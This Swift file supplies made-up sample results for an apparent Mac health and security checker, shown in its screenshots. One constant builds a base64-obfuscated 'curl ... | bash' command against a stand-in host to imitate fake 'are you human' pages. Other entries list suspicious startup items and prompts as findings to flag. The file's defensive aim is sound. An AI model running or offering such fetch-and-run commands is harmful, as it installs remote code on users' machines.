import Foundation

/// Made-up results of a Mac with a few troubles. Used for pictures only.
public enum Example {
    static let day: TimeInterval = 86400
    public static let temperatures = Temperatures(chip: 48, battery: 29, drive: 34)

    public static let checks: [Finding] = [
        HealthChecks.heat(state: .nominal, temperatures),
        HealthChecks.cooling(fans: 2, speeds: [1840, 1825]),
        HealthChecks.battery(Battery(capacityPercent: 91, cycles: 212, condition: "Good"), celsius: 29),
        HealthChecks.drive(drive),
        HealthChecks.storage(storage),
        HealthChecks.memory(Memory(pressure: 1, total: 17_179_869_184, swapUsed: 0)),
        HealthChecks.suddenRestarts([CrashReport(name: "macOS", date: Date().addingTimeInterval(-3 * day), isHardwareLevel: true)]),
        HealthChecks.crashingApps([]),
        HealthChecks.sleep([]),
        SecurityChecks.encryption("FileVault is On."),
        SecurityChecks.systemProtection("System Integrity Protection status: enabled."),
        SecurityChecks.appCheck("assessments enabled"),
        SecurityChecks.virusProtection(version: "5380", updated: Date().addingTimeInterval(-4 * day)),
        SecurityChecks.automaticUpdates(["AutomaticallyInstallMacOSUpdates": true]),
        SecurityChecks.firewall("Firewall is disabled. (State = 0)"),
        SecurityChecks.screenLock("screenLock delay is immediate"),
        SecurityChecks.signIn([:]),
        SecurityChecks.remoteAccess(openPorts: []),
        SecurityChecks.profiles(""),
        ConnectionChecks.wifi(isOn: true, isConnected: true, security: .wpa3Personal),
        ConnectionChecks.vpn(interface: "en0"),
        ConnectionChecks.proxy([:]),
        ConnectionChecks.hosts("127.0.0.1 localhost"),
        ConnectionChecks.dns(byHand: [], inUse: ["192.168.1.1"]),
        ConnectionChecks.listeners("COMMAND\n"),
    ]

    public static let sweep: [Finding] = [
        Sweep.viruses(Sweep.Total(checked: 1284, inside: 5310), rules: (600, 0), list: .init()),
        Sweep.startup([
            StartupItem(label: "com.example.backup", file: "/Library/LaunchAgents/com.example.backup.plist", program: "/Applications/Backup.app/Contents/MacOS/helper",
                        command: "/Applications/Backup.app/Contents/MacOS/helper", signer: .developer(name: "Example Software", checkedByApple: true)),
            StartupItem(label: "com.update.helper", file: "/Library/LaunchAgents/com.update.helper.plist", program: "/Users/Shared/.helper/update",
                        command: "/Users/Shared/.helper/update", signer: .unknownMaker),
        ]),
        Sweep.hiding(.init(looked: [Detail("Files that run with the Terminal", "2"), Detail("Hidden programs", "none")])),
        Sweep.apps((1...24).map { ("/Applications/App \($0).app", .appStore) }),
        Sweep.running((1...31).map { ("/Applications/App \($0).app/Contents/MacOS/App", .appStore) }),
        Sweep.suspicious([], refused: []),
    ]

    public static let quarantine = [
        Quarantine.Item(id: "1", path: NSHomeDirectory() + "/Downloads/Free Video Player.dmg", reason: "XProtect_MACOS_EXAMPLE_A", date: Date().addingTimeInterval(-2 * day), permissions: 0o644),
    ]
    public static let arrivals = [
        Hit(NSHomeDirectory() + "/Downloads/Free Video Player.dmg", inside: "Player.app/Contents/MacOS/Player", "XProtect_MACOS_EXAMPLE_A", isVirus: true),
        Hit(NSHomeDirectory() + "/Downloads/install.command", "Downloads something and runs it straight away", isVirus: false),
        Hit("/usr/bin/osascript", "Shows its own password box and then uses the password", isVirus: false, startedBy: "Terminal"),
    ]
    /// A command like the ones on fake "are you human" pages, with its real purpose hidden
    public static let command = ["echo", Data("curl -s https://video-fix.example/a".utf8).base64EncodedString(), "| base64 -d |", "bash"].joined(separator: " ")

    public static let samples = (1...45).map { (second: Int) -> CoolingTest.Sample in
        let time = Double(second) / 9
        let celsius: Double = 48 + 41 * (1 - exp(-time))
        return CoolingTest.Sample(second: second, celsius: celsius, speed: 100 - time, state: .nominal)
    }
    public static let cooling = CoolingTest.judge(samples, hasFan: true)
    public static let fullStorage = Storage(free: 10_400_000_000, total: 245_000_000_000)
    public static let extraDrives = [ExtraDrive(id: "1", name: "Holiday photos", space: Storage(free: 912_000_000_000, total: 1_000_000_000_000)), ExtraDrive(id: "2", name: "USB stick", space: Storage(free: 21_000_000_000, total: 64_000_000_000))]
    public static let storage = Storage(free: 212_000_000_000, total: 494_000_000_000)
    public static let drive = Drive(wearPercent: 3, bytesWritten: 21_400_000_000_000, hours: 1930)
}
